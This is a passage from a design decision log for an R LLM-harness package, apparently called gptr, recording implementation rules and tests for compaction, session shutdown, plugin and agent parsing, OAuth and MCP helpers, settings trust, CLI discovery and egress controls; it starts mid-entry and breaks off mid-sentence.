     (`prompt_elided_images()`) with `[image omitted: gptr$plot("<id>")]`, byte for byte P06
     `images_elide()` (id = 8 hex of sha256), in the projection only (not `extra`), so context,
     view, hash and estimate are what P06 sends (IC-67; reimplemented in L3, architecture 2.2); the
     request after an elision is a stated break (its epoch counts the entry).
- Contract-visible: none.
- Tests: test-prompt-cache.R: refreeze (IC-52), thinking clamp, elided images (IC-67) (3 tests).
  Evidence: progress/P07.md Task 10.
- Open (P06): the one request at which P06 newly elides images is estimated before `images_elide()`
  runs and overcounts; a fix needs `run_build()` to re-estimate after appending the elision entry.

## D-082 - P13 System 1 emulation: validated canonical answers, preflight first, failure classes, interrupt release (2026-10-04)
- Rule: IC-74 (07-local-ollama.md sections 2.1, 3, 5) and IC-19 change the plan; prompt,
  `<document>` escaping, closed schema, fence stripping, rescaling, confidence formulas,
  `engine = "emulated:structured"`, `calibrated = FALSE` follow it.
  1. `s1_emu_wire()` decodes once into canonical records: noul `list(type = "noul", prob)`; choice
     and score `probabilities` as a named double vector in request order; score also `legend`.
  2. `gptr_error_s1_response` for answers not keyed by exactly the questions asked, labels not
     exactly the allowed ones, a value not finite in [0, 1], or a reply that is not a JSON object.
  3. A choice or score whose stated probabilities are all 0 is refused, never made uniform; any
     other sum is rescaled.
  4. A stop other than `stop` is `s1_response`, never retried; a failed stream is classed by its
     `error` event (`s1_emu_failed()`): `timeout*`/`network` -> `s1_connection` (retried); else a
     known status -> `s1_status_class()`; abort, local failure or no class -> `s1_response`; P04's
     `redirect`, `spend_cap`, `retry_after` keep their class but are never retried (contract 2.2,
     IC-64); the event class is the condition's `error_type`.
  5. `s1_emu_ready(model, safety)` runs before the notice, schema or any state serialisation: a
     classifier model is `gptr_error_not_available`, then P05's `s1_preflight()` on its provider;
     `s1_emulate_classify()` reads `opts[["safety"]]`/`opts[["signal"]]`, `s1_emulate()` takes the
     run's `safety` (NULL: local-only).
  6. Unreported token counts are NA (`s1_count()`); message fields are read with `[[` (D-076).
  7. `s1_emulate_classify()` shows the same once-per-process uncalibrated notice as `s1_emulate()`
     (IC-19).
  8. An emulated request belongs to no session: the context's `session_id` is NULL (P04 logs under
     "nosession"; no OpenRouter session header).
  9. Each request gets its own signal (`s1_emu_signal()`: reads the caller's `opts$signal`, never
     writes it) and stays listed until it reports; both entry points abort open requests on exit
     (`s1_emu_release()`), ending each stream and its watch task (07 section 5).
  10. A completed but refused reply carries its `usage`, and `s1_dispatch()` adds the usage of any
      failed outcome that has one; a transport failure adds nothing (the call's usage is not made
      NA), and the call's sums (Task 8's `s1_usage_log()`) omit earlier failed rounds (`s1_drive()`
      keeps each element's last round).
- Contract-visible: `s1_emulate(model, states, questions, safety = NULL)` (contract 7.13 lists the
  three-argument form; simplicity DEF-2); emulated request context `session_id = NULL` (contract
  8.1).
- Tests: test-s1-emulate.R: IC-74 block (7 tests) and review round 1 block (5 tests). Evidence:
  progress/P13.md Task 6 and Simplicity DEF-2.
- Open: `s1_request()` hands the `s1-emulate` adapter's `classify$run` the classifier record, which
  `s1_emu_ready()` refuses, so that adapter cannot answer through `s1_request()`; `s1_answers()`
  calls `s1_emulate()` directly.

## D-083 - P07 harness state: objects oldest first, classless rows give no shape, budgets hold, seven fields (2026-10-04)
- Rule: `extract_state()`, `compact_state_merge()` and the checkpoint body change as below;
  `compact_state_empty()`, `compact_objects()` and the user and decision extraction follow the plan.
  1. Objects run oldest to newest: `compact_object_set()` moves a reassigned name to the end (newest
     code), and the merge lays the previous state's objects first, so the 800-token budget drops the
     oldest.
  2. `compact_shapes()` leaves out snapshot rows without a class (unforced promises, active
     bindings; P09 `env_snapshot()`, contract 7.9), which show `?`, and reads an `NA` shape as
     empty.
  3. `compact_user_messages()` keeps the whole list (line numbers and omission line) within 2,000
     tokens (architecture 12.2): if first and newest do not fit, one within half the budget stays
     whole and the other is cut to the rest, else each to half; `compact_clip()` cuts by characters
     with `block_truncated`.
  4. `compact_decisions()` keeps the newest decisions within 300 tokens after a
     `(<n> earlier decisions omitted)` line; the newest alone over budget is cut, not dropped.
  5. The state always has its seven fields: the merge assigns `a["plan"] = list(...)` (contract
     7.7).
  6. Only text holding a complete `<proposed_plan>` block gives the plan, and such text never
     replaces an earlier complete plan.
  7. Calls are held in transcript order and dropped when the result with the same `tool_call_id` is
     an error, so no file or skill of a failed or denied call is listed; a call without a result
     counts; `compact_assigned_names()` uses `compact_object_set()`.
- Contract-visible: none.
- Tests: test-prompt-compact.R: three Task 12 tests (object order, shapes, session-file round trip)
  and the Task 12 review round 1 block (5 tests). Evidence: progress/P07.md Task 12.

## D-084 - P17 template arguments: split on ASCII whitespace in every locale, in linear time (2026-10-04)
- Rule: only `template_args_parse()` (Pi `parseCommandArgs()`) changes; its signature and results on
  UTF-8 input are the plan's.
  1. Whitespace is the fixed set of the command pattern's PCRE `\s` (space, tab, newline, vertical
     tab, form feed, carriage return) in every locale; U+3000 and other Unicode spaces are ordinary
     characters (architecture 6.6; report 05).
  2. Each character is tagged with its argument number and each argument joined once (linear, not
     `paste0()` per character).
  3. Input is made UTF-8 before it is joined: `paste(as_utf8(x), collapse = " ")`, as
     `template_substitute()`.
- Contract-visible: none.
- Counts: every later P17 count for test-skill-templates.R is 16 higher than the plan's (IC-74).
- Tests: test-skill-templates.R: Task 5 adaptations (D-084) (2 tests) and Task 5 review round 1 (1
  test). Evidence: progress/P17.md Task 5.

## D-085 - FIX-1 GC-time session shutdown: lock and live entry at once, session_shutdown at the next safe point (2026-10-04)
- Rule: P06's `session_finalizer()` no longer calls `ev_dispatch()`; P02's registry loops tolerate
  records removed under them.
  1. The finalizer removes the shell's `the$live` entry, releases the file lock (in `tryCatch()`)
     and queues the shutdown with `ev_defer()` (one uniquely keyed binding in the registry's
     `deferred` env); lock and entry stay immediate (architecture 5.1; a deferred release could free
     a new shell's lock on the same file, and a dead shell would stay in `session_by_id()` and
     `live_all()`).
  2. `ev_drain()` dispatches the queue at safe points: `registry_enter()` callers (`ev_dispatch()`,
     `registry_get()`, `registry_all()`, `registry_names()`, `gptr_registry()`, `ext_load()`,
     `ext_activate()`, `ext_unload()`, `gptr_reload()`, `registry_session_drop()`), `session_new()`
     and `session_attach()`; reason `"gc"`, id, `turn` and collection time are kept and rank-0
     records drop after the handlers (IC-69).
  3. No drain under registry work (`reg$busy`) or inside a drain (`reg$draining`); an event deferred
     during a drain is taken by it, never nested; each item is removed before dispatch; a failing
     dispatch is a diagnostic.
  4. `live_new()` calls `ev_drain(session = id)` before registering a shell under an id, even under
     registry work, so a collected shell's shutdown never reaches the new shell.
  5. `live_unload()` drains (forced) before and after the `unload` shutdowns; `live_exit()`, an exit
     finalizer on `the$live` registered in `on_load()`, drains (forced) after every session's; a
     replaced `the$live` makes the old one inert.
  6. `registry_recs()` uses `mget(ifnotfound = list(NULL))` and drops missing ids;
     `registry_session_drop()`, `ext_unload()`, `gptr_reload()`, `check_in_scratch()` and
     `check_factory()` use `get0()` and skip a missing entry.
  7. Queue and counters are registry fields (`deferred`, `deferred_seq`, `busy`, `draining`;
     `registry_new()`), no new field of `the` (contract 7.0); a GC-time shutdown is queued in the
     live registry, never gptr_check()'s scratch (`reg$check_origin`, simplicity DEF-1).
- A direct `ev_dispatch("session_shutdown", ...)` still dispatches and drops at once; an idle
  session's queued shutdown waits for the next gptr call that reaches a safe point (P04's reactor
  pump is not one).
- Contract-visible: a GC-time `session_shutdown` (reason "gc") is dispatched at the next safe point,
  not during collection; architecture 5.1 and contract 7.0 unchanged.
- Tests: test-session-live.R: FIX-1 block (7 tests); test-ext-registry.R: 2 FIX-1 tests;
  test-ext-check.R: deferred shutdown during a check. Evidence: progress/fixes.md Task FIX-1;
  progress/simplicity.md DEF-1.

## D-086 - P17 agent files: malformed mode, turn limit and tools are dropped or diagnosed, never thrown (2026-10-04)
- Rule: `agent_file_parse()` changes as below (contract 11.13: failures are diagnostics, never
  errors); `agent_dir_specs()` reads `p[["name"]]`; the rest is the plan's.
  1. `mode` and `permissionMode` must be a single string; a sequence is dropped like an unknown mode
     (backend `auto`; the child keeps its parent's mode unless item 3 gives one; 04 section 6.1).
  2. `agent_max_turns()` accepts one number or its text that is a whole number in
     1..`.Machine$integer.max`; anything else (a sequence, a map, `2.7`, `true`) is `NULL`, the
     default limit.
  3. The mode is `agent_mode(mode)` unless `mode` is Pi's backend value, falling back to
     `agent_mode(permissionMode)`; gptr's `mode` wins when both are permission modes.
  4. A present `tools` that gives no names (`fm_chr_list()` NULL: nested sequence, `[]`, `""`) is
     ignored with the `builtin:agents` diagnostic "tools must be a comma list or an array of names;
     ignored".
- Contract-visible: the new `builtin:agents` diagnostic of item 4.
- Counts: every later P17 count for test-subagent-defs.R is 46 higher than the plan's (Task 8: 57 ->
  103), and acceptance row 1 rises by 46 (IC-74).
- Tests: test-subagent-defs.R: Task 7 adaptations (D-086) (4 tests) and Task 7 review fixes (D-086)
  (3 tests). Evidence: progress/P17.md Task 7.
- Open (P19): how a child whose declared tools all map to nothing is scoped.

## D-087 - P07 compaction runs: envelope, run model and safety, fallbacks, re-announced state, usage, images (2026-10-04)
- Rule: `compact_run()` and the checkpoint compactor change as below (contract 4.5, 10.2, IC-69,
  IC-74); `compact_last()`, request text, header, skills, `builtin_compaction()`, the threshold, 20%
  growth and cold rules follow the plan.
  1. `compact_event()` builds `session_before_compact` and `session_compact` with `ev_new()` (full
     envelope: `run`, `agent`, `turn`; contract 4.5, 10.4).
  2. Inside a run with a resolved model `compact_target()` uses it; an `overflow` compaction of a
     router session asks `router.call` (reason "compaction", 10.2 `router`), falling back to the
     run's model; without a run model a router session asks `router.call` and others resolve through
     the catalog; the request carries `run$opts$safety` to `provider_stream()`. After a silent
     overflow the router is asked twice; at a run's first boundary a session-only provider does not
     resolve, so `compact.should` is FALSE there.
  3. A request that cannot start (preflight, missing key, disabled provider) is a diagnostic and
     gives no reply; the checkpoint keeps the harness state alone.
  4. An empty reply is asked again once.
  5. Withdrawn: the continuation line is the plan's, repeating the latest request whole (overflow
     surfaces after the one compact-and-retry, INFRA-26; IC-71 prevents loops).
  6. A `session_before_compact` result without content blocks is a `malformed_result` diagnostic and
     the compactor runs; a plugin compactor's blockless result falls back to `checkpoint`; the
     harness's `reason`, `strategy`, `tokens_after` replace a result's `details` fields.
  7. `compact.should`: a plugin's bare `TRUE` carries reason `"threshold"`; an `NA` token count or
     idle time is no evidence.
  8. `compact_run()` refuses a `reason` outside contract 10.4's four or a non-string `focus`
     (`gptr_error_invalid_argument`) and uses `check_choice()`'s value (the whole vector reads
     `"threshold"`).
  9. The `<mode>` block comes from the registered `mode` context block; a dropped project block is
     hashed with `context_text_hash()`.
  10. After the compaction entry `compact_run()` appends `compact_operator_state()` of the
      post-compactor path: one `tool_change` with every by-value declaration (newest per name), one
      with the newest member line per key, the newest `section_patch` per section (a removal stays a
      removal); items visible in kept entries are left out; `tokens_after` counts them.
  11. A result `state` that is not a list is a `malformed_state` diagnostic replaced by
      `extract_state()`; the merge ignores a stored non-list state.
  12. The run is read once (`compact_live_run()`); the checkpoint wait ends when it aborts or
      settles (`compact_run_halted()`), `compact_ask_once()` cancels the transfer, and nothing is
      retried or recorded.
  13. `compact_ask()` sums every attempt's usage (`compact_usage_sum()`); an unknown count or cost,
      or a reply without a usage record (P05 `usage_as()`), makes the sum unknown; a single reply
      without a record leaves no `usage`.
  14. With no resolvable model the token count is NA in both events and the entry omits
      `tokensBefore` (contract 4.6); a compactor given NA estimates `tokens_before` with its own
      model.
  15. `compact_request_images()` puts the latest request's image blocks (user messages back to the
      newest with text; a compaction entry on the way gives its images) before the continuation
      line; elision by id applies; `tokens_after` counts them.
- Contract-visible: compaction events carry the full 4.5 envelope; `compact_run()` argument refusals
  (10.4); diagnostics `malformed_result`, `malformed_state`; unknown `tokensBefore` omitted (4.6); a
  compaction may carry images. No section amended.
- Tests: test-prompt-compact.R: Task 13 adaptations and review fixes (rounds 1 and 3) blocks (20
  tests). Evidence: progress/P07.md Task 13.

## D-088 - P17 plugin resolution: non-object manifests, newest existing install, `~` via user_home(), key as name (2026-10-04)
- Rule: `plugin_resolve()`, `plugin_manifest_read()` and `plugin_from_dir()` change as below;
  `plugin_api_req()`, `plugin_from_package()` and the resolution order are the plan's.
  1. A `plugin.json` that is not a JSON object (string, number, boolean, array, null) is the
     `user`/`plugin`/`manifest` diagnostic "<file>: the manifest is not a JSON object" and gives
     `NULL`, as invalid JSON (contract 7.17).
  2. An installed Claude plugin uses the newest entry whose `installPath` exists; non-object
     entries, a plugin not given as an array of entries, or a non-object file are skipped; a
     `lastUpdated` that is not one string sorts last.
  3. A name is tested with `dir.exists(path_norm(name))`, so `~` expands with `user_home()`, never
     R's expansion (IC-63).
  4. An installed Claude plugin, `plugin_from_dir(path, key, "claude-plugin")`, keeps a manifest
     name that is one non-empty string, else uses the installed key without `@<marketplace>`; a
     directly given path is still named after its directory.
- Contract-visible: the manifest diagnostic of item 1; installed Claude plugins without a manifest
  name are named by their key.
- Counts: every later P17 count for test-ext-plugins.R is 175 higher than the plan's (82 -> 257 at
  Task 9, 133 -> 308, 166 -> 341, 184 -> 359); acceptance 1 is 745 (with D-072, D-074, D-084,
  D-086), 3a 359 and 4c 522 (IC-74; D-129 raises 1 and 4c again).
- Tests: test-ext-plugins.R: Task 9 adaptations (D-088) (5 tests). Evidence: progress/P17.md Task 9.

## D-089 - P18 OAuth helpers: UTF-8 percent-encoding, first-`=` query split, exact fields, token challenges (2026-10-04)
- Rule: `R/auth-oauth.R` differs from the plan literal in six places (the plan's 8 tests kept):
  1. `form_encode()` escapes `as_utf8()` values with `curl::curl_escape()`, so a value holding `%xx`
     survives; an all-`NULL` field list gives `""`.
  2. `query_parse()` splits each pair at its first `=`, skips empty pairs and decodes with
     `curl::curl_unescape()` (a malformed escape stays as typed).
  3. `oauth_parse_redirect()` and `oauth_check_metadata()` read fields with exact `[[` (no partial
     match of `code_x`, `issuer`, `error_description`).
  4. `oauth_parse_challenge()` also reads RFC 7235 token values and quoted-pair escapes; parameter
     names are lower-cased.
  5. `oauth_check_metadata()` refuses an authorization or token endpoint that is not one non-empty
     string.
  6. `oauth_authorize_url()` joins a scope vector with spaces and drops empty scopes.
- Contract-visible: none.
- Tests: test-auth-oauth.R: "encoding keeps percent signs, padding and malformed escapes; fields
  match exactly" (+9 expectations, so later P18 plan counts for the file are 9 higher). Evidence:
  progress/P18.md Task 1.

## D-090 - P18 MCP wire helpers: one-pass placeholders, strict scalars, exact big integers, tolerant caches (2026-10-04)
- Rule: `R/mcp-client.R` differs from the plan literal in six places (the plan's 7 tests kept):
  1. Placeholders expand in one pass (`mcp_expand1()`): a variable's value is spliced literally, a
     `:-` default is expanded in turn (`${DB:-${workspaceFolder}/data.db}`); `NA` stays `NA`; a
     default with an unbalanced `{` stays unexpanded.
  2. A value that is not one finite non-missing scalar is `gptr_error_invalid_argument`; a whole
     number beyond the integer range up to 2^53 - 1 is sent verbatim with every digit (RFC 8259
     section 6), an `integer` beyond that is an argument error; a length-1 `NA` is omitted at every
     level (also under `anyOf`).
  3. `mcp_value()` simplifies with `jsonlite::parse_json(simplifyVector = TRUE)` (never reads its
     input as a file or URL).
  4. A cache file that is not a JSON object, or an era entry whose `era` is not
     `"modern"`/`"legacy"` or whose `date` is not one string, reads as absent; `mcp_era_get()` uses
     exact `[[`; `mcp_tools_cache_fresh()` always returns a flag.
  5. `mcp_log_append()` joins text given in pieces and removes the old `.1` before rotating (Windows
     `file.rename()` does not replace).
  6. Env and header maps go through `mcp_map_chr()` (numbers and logicals become JSON text, names
     kept); secret registration skips unnamed env entries. P18 Task 6 uses it instead of
     `mcp_chr()`/`mcp_named_chr()` (P18-S).
- Contract-visible: an MCP tool argument that cannot become one scalar, or an `integer` beyond
  2^53 - 1, is `gptr_error_invalid_argument`; no section amended.
- Tests: test-mcp-client.R: 4 blocks (literal one-pass placeholders, scalar errors and big integers,
  non-object cache files, 5 MB log rotation; +22 expectations, so later P18 plan counts for the file
  are 22 higher). Evidence: progress/P18.md Task 3.

## D-091 - P08 settings files: local_only validated, released locks not stale, tool named, safe rewrites (2026-10-04)
- Rule: `R/gptr-config.R` Task 1:
  1. `settings_check_providers()`: every `providers.<id>` is an object and `local_only`, when given,
     is `TRUE` or `FALSE` (`arg = "providers.<id>.local_only"`; IC-74, 07 section 5); `NULL` is
     unset (strict `TRUE`). The protected value comes from the user file and the session layer only
     (D-094 item 1, D-114 item 2).
  2. `lock_stale()` (P03's since D-153): an unreadable pid file, a missing lock directory or an
     unknown age is not stale (the 50 x 100 ms loop retries, IC-71); a lock older than 30 s is.
  3. `control_check()` fills `gptr_error_permission`'s `tool` from `run$tool_call$name` (else
     `"r"`), as P06's `session_control_check()` does.
  4. `settings_write()` loads the file with `settings_file_load()` (strict): text that is not a JSON
     object is `gptr_error_workspace` (`path`), signalled under the lock before writing, file and
     cache entry unchanged (P11 re-signals it unchanged); a blank file is `{}`; layered reads stay
     lenient (a diagnostic, empty).
  5. `settings_write()` merges into the unsimplified `json_decode()` object, so keys it does not
     change keep their JSON types; it returns the merged value as `settings_read()` simplifies it.
- Contract-visible: `gptr_error_invalid_argument` (`arg = "providers.<id>.local_only"`);
  `gptr_error_workspace` (`path`) for a settings file that is not a JSON object on write (contract
  11); `gptr_error_permission$tool` names the running tool (IC-53).
- Tests: test-gptr-config.R: 5 blocks (local_only TRUE or FALSE, refusal names the tool call,
  non-object file refused, JSON form kept, lock gone or being released; +40 expectations). Evidence:
  progress/P08.md Task 1.

## D-092 - P08 project trust: both .env files gated, canonical ctime-keyed fingerprint, decisions bound to state (2026-10-04)
- Rule: Task 2 trust code (IC-52; consumed through `trust.get` and `trust_resolve()`):
  1. `trust_gated_paths()` takes P03's `dotenv_project_files()`, so `.gptr/.env` and `.env` are both
     gated.
  2. The fingerprint cache stamp also holds the ctime (adds nothing on Windows); the hashed text is
     `canonical_json()` of `{relative path: sha256}`; an unreadable gated file hashes as
     `"unreadable"`.
  3. `trust_store()` loads `trust.json` strictly (`trust_load()`): a file or `projects` that is not
     an object is `gptr_error_workspace` (`path`) under the lock, bytes unchanged; `trust_read()`
     reads it as no records and `trust_record()` ignores an entry that is not an object; other
     projects and fields (`base_url_confirmed`) are kept.
  4. A `project_trust` answer other than `"yes"`/`"no"` (contract 10.4) is a `builtin:gateway`
     diagnostic and has no opinion.
  5. The non-interactive notice is once per root and fingerprint; with a trusted record the notice
     and the question list changed, added and removed files; a never-trusted project is not told
     "changed since".
  6. `trust_store()`/`trust_mark()` take the fingerprint the handlers and the human saw;
     `trust_resolve(root)` reads `trust_holds(root)` directly; `settings_write()` reads trust under
     the settings lock and keeps D-091 items 4-5.
  7. Deleting P17's test-side `local_trust_record()` (D-074 item 3) moved to P08 Task 9: done (D-114
     item 7).
  8. gptr's own `settings.json` write carries trust over only when every other gated file is
     unchanged and the file holds exactly gptr's bytes (`trust_own_write()`, `trust_holds()$fp`,
     `settings_file_write()` returns the sha256); otherwise trust lapses and the human is asked
     again.
- Contract-visible: `gptr_error_workspace` (`path`) for an unreadable `trust.json` on write; a
  malformed `project_trust` decision is a diagnostic (contract 10.4); the notice and question name
  the changed files.
- Tests: test-gptr-config.R: 9 Task 2 blocks (both .env files, same-size mtime reset, own write
  kept/not restored/not carried over twice, unreadable trust.json, other projects kept, malformed
  answer; +59 expectations). Evidence: progress/P08.md Task 2.

## D-093 - P20 CLI discovery: per-OS PATH test, directory and option checks, IC-65 orders, execute bit (2026-10-04)
- Rule: `pcli_find()` and its tests (`R/cli-common.R`):
  1. The PATH test no longer mocks `pcli_is_windows()`; it creates `pcli_exe_names("claude")[[1L]]`,
     so each OS runs its own branch (source unchanged).
  2. A directory in `options(gptr.cli_path)` is `gptr_error_cli_missing` (contract 7.20), message
     "does not exist or is a directory".
  3. `options(gptr.cli_path)` is `NULL` or a list named `claude` and/or `codex` (04 3.1): no names,
     another or a duplicated name is `gptr_error_invalid_argument`
     (`arg = "options(gptr.cli_path)"`, via `arg_abort()`), cached as
     `error = "invalid options(gptr.cli_path)"` for `status()`; an empty list is `NULL`.
  4. Tests pin IC-65: a native `claude.exe` anywhere on PATH comes before an earlier `claude.cmd`
     (07 6.2); the Unix install locations are exactly `~/.local/bin`, `/opt/homebrew/bin`,
     `/usr/local/bin`, `~/.npm-global/bin` (plus `~/.claude/local` for claude).
  5. `pcli_codex_vendored()` returns `normalizePath(<hit>, winslash = "/")`.
  6. On Unix an install location without the execute bit is skipped, as on PATH; shims are exempt.
- Contract-visible: `options(gptr.cli_path)` is validated (`gptr_error_invalid_argument`); a
  directory is `gptr_error_cli_missing`; no section amended.
- Tests: test-cli-common.R: 4 blocks added, 1 changed (PATH scan, execute bit, native before shim,
  Unix locations, cli_path names; the execute-bit block skips on Windows; +17 expectations, on
  Windows +14 and SKIP 1). Evidence: progress/P20.md Task 1.

## D-094 - P08 settings layers: only humans relax local_only, project base URLs confirmed, dotted keys merge (2026-10-04)
- Rule: Task 3 settings layers (`R/gptr-config.R`):
  1. `settings_guard()`: in the user file and the session layer (human) `local_only` may be `FALSE`
     (a non-logical counts as `TRUE`); project files (trusted or not) and `options()` only tighten;
     an untrusted project contributes only `local_only = TRUE` of `providers`.
     `settings_local_only(provider = "ollama")` returns the protected value (IC-74; 07 sections 2.1,
     5), frozen into `run$opts$safety$ollama_local_only` (D-114 item 2).
  2. A project `providers.<id>.base_url` applies only when the project is trusted and the URL is in
     `trust.json` `base_url_confirmed` (contract 11.8) or confirmed by `gptr_confirm()` once per
     project, provider and URL (recorded in `trust.json` when the trust is recorded, else kept for
     the process; a "no" holds for the process); with nobody to ask it is unused, with one notice,
     and the lower layer's URL stays; URLs in messages pass `redact()` (contract 11.2; architecture
     6.5).
  3. `settings_layered(key, path)`: the option layer and then the session layer each merge
     `gptr.<key>` and each dotted name down to the key (less specific first, key by key, through the
     guard), in contract 11.2's order; the source is the highest layer whose contribution reaches
     the key; a contribution the guard empties is none, and a provider entry it empties is dropped.
  4. Every setting with `scope = "user"` (core `egress`, user-only plugin settings) is read from its
     default and the user file only, dotted names included.
  5. A key present with JSON null in a file is a value (a null `compact_at` disables the cap,
     contract 11.2, D-067); `settings_write()` still removes a key patched with `NULL`.
  6. A key without a `setting` spec has `gptr_option_defaults[[key]]` as its default layer.
  7. `print(<gptr_config>)` redacts provider `headers` before the 60-character cut; numbers print
     without scientific notation; a value `json_encode()` cannot encode prints as `<class>`.
  8. A legacy `.gptr/settings.local.json` whose `permissions` is not an object is ignored.
  9. `settings_spec()` returns the core entry for `providers` and `egress`; a dotted key below them
     resolves inside the object; the default passes `settings_guard()`; `settings_local_only()`
     reads the core `providers` object directly (IC-74; contract 11.2).
- Contract-visible: `settings_local_only()`; a project base URL needs trust plus a confirmation
  recorded in `trust.json` `base_url_confirmed` (contract 11.8); a registered spec cannot redefine
  `providers` or `egress`.
- Tests: test-gptr-config.R: 11 Task 3 blocks (local_only from projects, options and humans; base
  URL confirmation and refusal; user scope; null values; settings.local.json; print; registered
  specs; session above dotted options; guard-emptied layer; +84 expectations). Evidence:
  progress/P08.md Task 3.

## D-095 - P20 version and capability probes: a failed probe run is an error and never cached; fake CLI if_null() (2026-10-04)
- Rule: `R/cli-common.R` and `inst/gptr/fixtures/fake_cli.R`:
  1. `pcli_run_failure(res)` ("timed out", "exited with status <n>", "ended without an exit status",
     `NULL` for status 0): `pcli_version()` reads a failed run as "version unreadable" (naming the
     failure); `pcli_probe()` records "help unreadable" and signals `gptr_error_cli_version`
     (`found` = the version, `required` = "`<cli> <args>` exiting with status 0"); neither caches
     the run, so the next use or `gptr_providers(check = TRUE)` probes again (contract 7.20). The
     Windows sandbox probe caches only answers and timeouts (D-106 item 6).
  2. The fake CLI script defines `if_null(a, b)` instead of an infix `%||%` with a lint suppression
     (plan note F2); behaviour unchanged.
- Contract-visible: a failed help probe is `gptr_error_cli_version` with `required` "`<cli> <args>`
  exiting with status 0" (a codex without `exec` reads "`codex exec --help` exited with status 2").
- Tests: test-cli-common.R: "a --version run that failed or timed out is unreadable and is not
  cached", "a help probe that failed or timed out is an error and is not cached" (+23 expectations).
  Evidence: progress/P20.md Task 2.

## D-096 - P15 document I/O: safe locks, md5 of the bytes read and written, refusal reasons, locked project file (2026-10-04)
- Rule: `R/doc-io.R` Task 4 (IC-51, IC-71):
  1. `doc_lock_stale()`: a missing directory, an unknown age or an unreadable pid file is not stale
     (the caller retries); an empty lock older than 30 s, a dead pid or an unparsable pid is (the
     rule of D-091 item 2).
  2. When writing the pid file fails after the `mkdir`, the lock directory is removed before the
     error propagates.
  3. NUL bytes are `gptr_error_doc_write` `reason = "encoding"`; a directory is `"missing"`.
  4. A read's md5 is `cli::hash_raw_md5()` of exactly the bytes read (same hex as
     `tools::md5sum()`), so any change during or after the read makes the next write a `conflict`
     (contract 7.15).
  5. `doc_eol_of()` picks CRLF only when at least as many lines end in CRLF as in bare LF; minority
     endings are normalised.
  6. A `record` value that is not a JSON object is replaced.
  7. `doc_write()` records the md5 of the bytes it wrote.
  8. A file that cannot be opened is `reason = "unreadable"`; one that vanishes between the size and
     the read is `"missing"`; callers re-raise every reason but `"conflict"`.
  9. `doc_project_transcript()` updates `transcript$target` in place and keeps the other keys
     (contract 11); a `transcript` that is not an object is replaced.
  10. `doc_project_update()` holds a `doc_lock_acquire()` lock at `<project file>.doc-lock` across
      the read and `settings_write()`; after 1 s against a live holder it goes ahead without it; the
      file is P08's `settings_path("user_project")`.
  Test rule: `test-doc-io.R` resolves `test_path()` fixtures before `local_project()`.
- Contract-visible: `gptr_error_doc_write` gains `reason = "unreadable"`; NUL bytes are
  `"encoding"`, a directory `"missing"`.
- Tests: test-doc-io.R: the 10 blocks under the D-096 headers (`^doc-io$` PASS 88, plan 41).
  Evidence: progress/P15.md Task 4.

## D-097 - P20 status and models: codex/default is an id the Codex route lists, status(check = TRUE) probes (2026-10-04)
- Rule: `R/cli-common.R` Task 3:
  1. For codex, `pcli_default_model()` uses the catalog id only when it is a full id of
     `pcli_models("codex")`, else the fallback `gpt-6-sol` (contract 11.10; architecture 8.4; the
     shipped catalog's `gpt-6.1-sol` is not on the Codex route, 08 2.C); claude keeps the catalog
     passthrough; adding a confirmed id to `pcli_models("codex")` lets the alias reach it.
     Superseded by D-391: `default` is the model the user's CLI starts with.
  2. `status(check = TRUE)` calls `pcli_probe()` (which runs `pcli_version()` first), so a recorded
     capability problem stays reported (contract 7.20); local runs only, never a model request.
  3. `pcli_plan_set()` reads an `info` or `unifiedWindows` that is not a list as empty, and a field
     that is not one string or number as NA.
- Contract-visible: `codex/default` resolves to `gpt-6-sol` unless the Codex route lists the catalog
  id; the plan test "CLI invocations always get full model ids" expects `gpt-6-sol` for a mocked
  `gpt-9-9`.
- Tests: test-cli-common.R: 3 blocks under "Task 3 review round 1 (D-097)" (+22 expectations); 1
  plan expectation changed. Evidence: progress/P20.md Task 3.

## D-098 - P20 turn helpers: stop watched children via stream_process_kill(), unknown usage, redacted wire log (2026-10-04)
- Rule: `R/cli-common.R` Task 4 (consumed by Tasks 5-10):
  1. `pcli_stop_child()` reads `state$watch` and `state$job` and, after the interrupt, the wait and
     `write_close()`, calls P05's `stream_process_kill(p, watch, job)` (D-018 item 1); a child
     without a watcher gets `kill_all(p)`; grace is P04's 2 s; the acknowledgement wait tests
     `!pcli_alive(p)` (D-018 item 4).
  2. `pcli_message()` falls back to `usage_as(NULL)` (all `NA`), and `pcli_done()`'s `done` event
     carries the message's usage (contract 4.5; IC-74, D-015, D-022); adapters pass `cost = NULL` to
     `usage_new()` when tokens but no cost are reported (D-015 point 3).
  3. Wire-log records are `json_encode(redact(rec, "persist"))`, as P04's `wire_log()`.
- Contract-visible: a CLI turn without reported usage has `NA` usage and cost; `done` carries
  `usage` (contract 4.5).
- Tests: test-cli-common.R: 3 blocks (unknown usage, watched child stopped through P05's glue,
  wire-log values redacted before encoding; +20 expectations, so later plan counts for the file are
  82 higher on macOS and Linux, 79 plus SKIP 1 on Windows, with D-093, D-095 and D-097). Evidence:
  progress/P20.md Task 4.

## D-099 - P08 replay and egress: effective endpoint, Ollama local-only control, own-id acks, ask only a human (2026-10-04)
- Rule: `replay_mode()`, `replay_guard()`, `egress_check()` (`R/gptr-config.R`) Task 4:
  1. `egress_state(p)` exempts an offline provider, and a local one only when its effective endpoint
     (`catalog_endpoint()`) is loopback; a local provider without an HTTP endpoint is not exempt;
     the refusal names the origin and why (IC-74; architecture 6.10; D-020 item 1).
  2. A loopback Ollama route provider (id `ollama` or api `ollama-system-one`) is exempt only while
     `settings_local_only("ollama")` and, in a run, the frozen `safety$ollama_local_only` hold;
     otherwise the acknowledgement is required (07 sections 2.1, 5); other local servers are not
     governed by this control.
  3. Acknowledgements, the condition's `provider` and the hint use the provider's own id (aliases
     resolved); an id not matching `^[a-z0-9][a-z0-9-]*$` is `gptr_error_invalid_argument`
     (`arg = "provider_id"`).
  4. `egress_record()` adds one entry under the user file's lock via `settings_file_load()`, keeping
     the other keys' JSON form; a file that is not a JSON object is never rewritten (IC-71).
  5. Besides `gptr_can_prompt()`, inside a run asking also needs the run's safety record (list or
     environment) to say `can_prompt = TRUE`, failing closed; otherwise `gptr_error_egress` (IC-43;
     IC-53 item 6).
  6. The question names the effective endpoint (`<id> (<origin>)`).
  7. `replay_guard()` resolves a string with `model_resolve(strict = FALSE)` before splitting; an
     unknown one names the provider before its first `/`, or itself; fields read with `[[`; `what`
     is one string; replay mode never discovers, prepares or contacts a provider, and refuses a
     local server, which is not offline (07 section 4).
  8. The temporary skip of "following the egress hint keeps the acknowledgements already given":
     removed in P08 Task 7 (D-108).
- Contract-visible: `gptr_error_egress` when a run cannot ask; `gptr_error_invalid_argument`
